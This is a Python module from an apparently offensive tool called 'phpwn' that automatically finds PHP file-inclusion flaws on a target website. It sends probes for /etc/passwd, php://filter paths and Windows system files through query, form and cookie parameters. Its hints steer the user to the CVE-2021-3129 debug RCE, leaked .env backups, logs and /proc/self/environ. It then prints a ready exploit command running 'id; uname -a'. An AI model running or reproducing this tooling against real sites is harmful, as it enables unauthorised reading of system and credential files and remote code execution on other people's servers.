# -*- coding: utf-8 -*-
#
# phpwn — sink discovery before the race
# © 2026 notnomoro — MIT — https://github.com/notnomoro/phpwn
#
"""Sink discovery.

Blind toolkits pick a parameter from page scrapes and start the race.  On a
framework router (Laravel, Symfony, SPA APIs) every parameter is ignored and
the run burns 60+ requests before reporting a vague failure.  This module
answers a smaller question first: *does the target react to the parameter at
all, and does it react like an ``include()``?*

Techniques, cheapest first:

1. baseline: three requests to the base URL, recording status/length/hash;
2. a path that cannot exist  -> an ignored parameter stays byte-identical;
3. ``/etc/passwd``           -> proof when the sink reads files;
4. ``php://filter``          -> proof on sinks that reject absolute paths;
5. ``C:/Windows/win.ini``    -> the same proof on Windows targets;
6. classify per parameter: ``confirmed`` / ``reactive`` / ``ignored``.

Nothing here is reported as a vulnerability without a reproduced delta.
"""

from __future__ import annotations

import hashlib
import secrets
import urllib.parse
from dataclasses import dataclass, field
from typing import List, Optional

from .recon import detect_os, scrape_param_names

# Substrings PHP prints when include() cannot open a path.
INCLUDE_MARKERS = (
    "failed to open stream",
    "failed opening",
    "include(",
    "include_once(",
    "require(",
    "require_once(",
    "no such file or directory",
    "failed to open required",
)

GENERIC_PARAMS = (
    "page", "file", "path", "view", "template", "include", "inc", "pg",
    "p", "doc", "folder", "root", "module", "url", "site", "load", "read",
    "content", "cat", "seccion", "sec", "lang", "idioma", "vista", "plantilla",
)

# (path, flag, marker): tried in order against every reactive parameter.
FILE_PROOFS = (
    ("/etc/passwd", "passwd", "root:x:0:0"),
    ("php://filter/resource=/etc/passwd", "passwd", "root:x:0:0"),
    ("C:/Windows/win.ini", "winini", "[fonts]"),
    ("php://filter/resource=C:/Windows/win.ini", "winini", "[fonts]"),
    ("C:/boot.ini", "winini", "[boot loader]"),
)

FRAMEWORK_SIGNS = (
    ("laravel", ("laravel_session", "xsrf-token", "whoops", "ignition",
                 "______________", "laravel")),
    ("symfony", ("symfony", "sf_redirect", "_profiler", "sf-toolbar")),
    ("wordpress", ("wp-content", "wp-json", "/wp-admin", "wordpress")),
    ("drupal", ("/sites/default/", "drupal")),
    ("codeigniter", ("ci_session", "codeigniter")),
    ("cakephp", ("cakephp", "cake_session")),
)

HINTS = {
    "laravel": [
        "Laravel routes every request through public/index.php, so ?page= often "
        "does not exist: look for a controller that include()s a view path.",
        "check /_ignition/health-check (CVE-2021-3129 - PHP 7.4/8.0 debug RCE), "
        "never public by default but often left open.",
        "turn on stack traces: force a 405/422 and read the leaked docroot.",
        "upload sinks (profile photo, /storage) usually serve static, not PHP.",
        "try .env backups: /.env.bak, /.env.old, /storage/logs/laravel.log.",
    ],
    "symfony": [
        "look for /_profiler and app_dev.php; the profiler leaks routes and paths.",
        "the framework router ignores ?file= unless a controller takes it.",
    ],
    "wordpress": [
        "plugin LFI surfaces: ?page=, ?template=, ?file=, ?download=",
        "check /wp-content/plugins and /wp-content/themes for include() calls.",
        "xmlrpc.php and /wp-json may expose extra parameters.",
    ],
    "drupal": [
        "check ?q= and Drupal 7 contrib modules with file includes.",
    ],
    "generic": [
        "mine links, forms and JS bundles for parameters the app actually reads.",
        "download backups (.php.bak, .php~, .zip) and read the include() calls.",
        "without a file-reading sink, check phpinfo, /proc/self/environ and the "
        "access log for other primitives.",
    ],
    "": [
        "no framework fingerprint: enumerate parameters from forms and JS, or "
        "feed your own list with --param-wordlist.",
        "download backups (.php.bak, .php~, .zip) and read the include() calls.",
        "without a file-reading sink the upload-progress chain cannot run.",
    ],
}


@dataclass
class Probe:
    param: str
    where: str               # query | post | cookie
    impossible: int = 0      # status of the "path cannot exist" probe
    ignored: bool = False
    warning: bool = False
    passwd: bool = False
    winini: bool = False
    delta: float = 0.0
    note: str = ""

    @property
    def kind(self) -> str:
        if self.passwd or self.winini:
            return "confirmed"
        if self.warning or self.delta >= 0.10:
            return "reactive"
        if self.ignored:
            return "ignored"
        return "unknown"

    def to_dict(self) -> dict:
        return {"param": self.param, "where": self.where, "kind": self.kind,
                "status": self.impossible, "delta": round(self.delta, 3),
                "note": self.note}


@dataclass
class Report:
    framework: str = ""
    evidence: str = ""
    os: str = ""                   # linux | windows | ""
    sink: str = "unknown"          # confirmed | reactive | none | unknown
    confirmed_param: str = ""
    probes: List[Probe] = field(default_factory=list)
    hints: List[str] = field(default_factory=list)
    note: str = ""

    def best(self) -> str:
        for kind in ("confirmed", "reactive"):
            for probe in self.probes:
                if probe.kind == kind:
                    return probe.param
        return ""

    def ordered(self) -> List[str]:
        def score(probe: Probe) -> tuple:
            rank = {"confirmed": 0, "reactive": 1, "unknown": 2, "ignored": 3}
            return (rank[probe.kind], probe.param)
        seen, ordered = set(), []
        for probe in sorted(self.probes, key=score):
            if probe.param not in seen:
                seen.add(probe.param)
                ordered.append(probe.param)
        return ordered

    def to_dict(self) -> dict:
        return {"framework": self.framework, "framework_evidence": self.evidence,
                "os": self.os, "sink": self.sink,
                "confirmed_param": self.confirmed_param,
                "note": self.note, "hints": self.hints,
                "probes": [p.to_dict() for p in self.probes]}


def _digest(body: str) -> str:
    return hashlib.sha1(body.encode("utf-8", "replace")).hexdigest()


def _delta(base_len: int, body: str) -> float:
    if base_len <= 0:
        return 1.0 if body else 0.0
    return abs(len(body) - base_len) / base_len


def detect_framework(headers: dict, body: str) -> tuple:
    blob = (" ".join(f"{k}: {v}" for k, v in headers.items())
            + "\n" + body[:60000]).lower()
    for name, signs in FRAMEWORK_SIGNS:
        for sign in signs:
            if sign in blob:
                return name, sign
    return "", ""


def fetch(client, target, probe_url: Optional[str], opts, where: str,
          param: str, value: str):
    """Send one probe through the chosen injection point."""
    if where == "post":
        return client.post_form(target.url, {param: value})
    if where == "cookie":
        return client.get(target.url, headers={"Cookie": f"{param}={value}"})
    return client.get(probe_url or target.merge({param: value}))


def template_url(target, opts, param: str, value: str) -> str:
    """Build the URL for --inject templates; {PATH}/{PARAM} are substituted."""
    tmpl = (opts.inject or "").strip()
    if not tmpl:
        return target.merge({param: value})
    if tmpl.startswith("/"):
        base = f"{target.scheme}://{target.host_header}"
        tmpl = base + tmpl
    if "{PATH}" in tmpl:
        return tmpl.replace("{PATH}", urllib.parse.quote(value, safe=""))
    if "{PARAM}" in tmpl:
        return tmpl.replace("{PARAM}", urllib.parse.quote(param, safe="")).replace(
            "{VALUE}", urllib.parse.quote(value, safe=""))
    return tmpl + ("&" if "?" in tmpl else "?") \
        + urllib.parse.urlencode({param: value})


def analyze(client, target, opts, log) -> Report:
    report = Report()
    base = client.get(target.url)
    if base.status == 0:
        report.note = f"connection failed: {base.error}"
        report.hints = HINTS[""]
        return report

    report.framework, report.evidence = detect_framework(base.headers, base.body)
    report.os = detect_os(base.headers, base.body)
    if report.framework:
        log.detail(f"framework    {report.framework} ({report.evidence})")
    if report.os:
        log.detail(f"os           {report.os} (by headers)")

    # Baseline variance: three reads of the same URL.
    samples = [(base.status, len(base.body), _digest(base.body))]
    for _ in range(2):
        again = client.get(target.url)
        samples.append((again.status, len(again.body), _digest(again.body)))
    lengths = [s[1] for s in samples]
    base_len = sum(lengths) // len(lengths)
    volatile = (len({s[2] for s in samples}) > 1
                or max(lengths) - min(lengths) > 0.02 * max(1, base_len))

    params: List[str] = []
    for name in [opts.lfi_param] if opts.lfi_param else []:
        params.append(name)
    try:
        page = client.get(target.url).body
    except Exception:  # noqa: BLE001
        page = ""
    for name in scrape_param_names(page):
        if name not in params:
            params.append(name)
    for name in getattr(opts, "extra_params", []) or []:
        if name not in params:
            params.append(name)
    for name in GENERIC_PARAMS:
        if name not in params:
            params.append(name)
    params = params[: opts.max_params]

    impossible = f"/phpwn-{secrets.token_hex(5)}/missing.php"
    where = opts.where
    for name in params:
        probe = Probe(param=name, where=where)
        url = template_url(target, opts, name, impossible) if where == "query" else None
        miss = fetch(client, target, url, opts, where, name, impossible)
        if miss.status == 0:
            probe.note = miss.error
            report.probes.append(probe)
            continue
        probe.impossible = miss.status
        probe.delta = _delta(base_len, miss.body)
        probe.ignored = (not volatile and miss.status == base.status
                         and _digest(miss.body) == samples[0][2])
        # A page can mention "include()" in its own text; only trust the
        # markers once the response actually moved.
        lowered = miss.body.lower()
        probe.warning = (not probe.ignored
                         and any(m in lowered for m in INCLUDE_MARKERS))
        if probe.ignored:
            probe.note = "identical to baseline"
            report.probes.append(probe)
            log.detail(f"param {name:<12} ignored (identical {base_len}B)")
            continue

        if not opts.param_check:
            probe.note = "reacts (proof skipped)"
            report.probes.append(probe)
            continue

        # Something changed: try the file-read proofs, Linux then Windows.
        for path, flag, marker in FILE_PROOFS:
            purl = template_url(target, opts, name, path) if where == "query" else None
            hit = fetch(client, target, purl, opts, where, name, path)
            if marker in hit.body:
                setattr(probe, flag, True)
                break
        if probe.winini:
            report.os = "windows"
            probe.note = "file read proven (win.ini)"
        else:
            probe.note = "reacts" if not probe.passwd else "file read proven"
        report.probes.append(probe)
        log.detail(f"param {name:<12} {probe.kind} ({probe.delta:+.0%} vs baseline)")

    kinds = {p.kind for p in report.probes}
    report.hints = list(HINTS.get(report.framework, HINTS[""]))
    if "confirmed" in kinds or "reactive" in kinds:
        param = next((p.param for p in report.probes if p.kind != "ignored"), "")
        report.hints = [
            f"next: phpwn exploit {target.url} "
            f"--lfi-param {param} -c 'id; uname -a'",
            "if the window misses, raise --rounds, --window and --chunk-delay",
        ] + report.hints[:1]
    if "confirmed" in kinds:
        report.sink = "confirmed"
        report.confirmed_param = next(
            p.param for p in report.probes if p.passwd or p.winini)
    elif "reactive" in kinds:
        report.sink = "reactive"
        report.confirmed_param = report.best()
    else:
        report.sink = "none"
        report.note = ("no parameter changed the response; the router probably "
                       "ignores them")
    return report


def guess_framework_headers(headers: dict) -> str:
    """Small helper used by tests."""
    name, _sign = detect_framework(headers, "")
    return name


def human_verdict(report: Report) -> str:
    verdict = {
        "confirmed": "file read confirmed",
        "reactive": "parameter reacts (include likely)",
        "none": "no sink found",
        "unknown": "inconclusive",
    }[report.sink]
    if report.sink == "confirmed" and report.os == "windows":
        verdict += " (windows)"
    return verdict
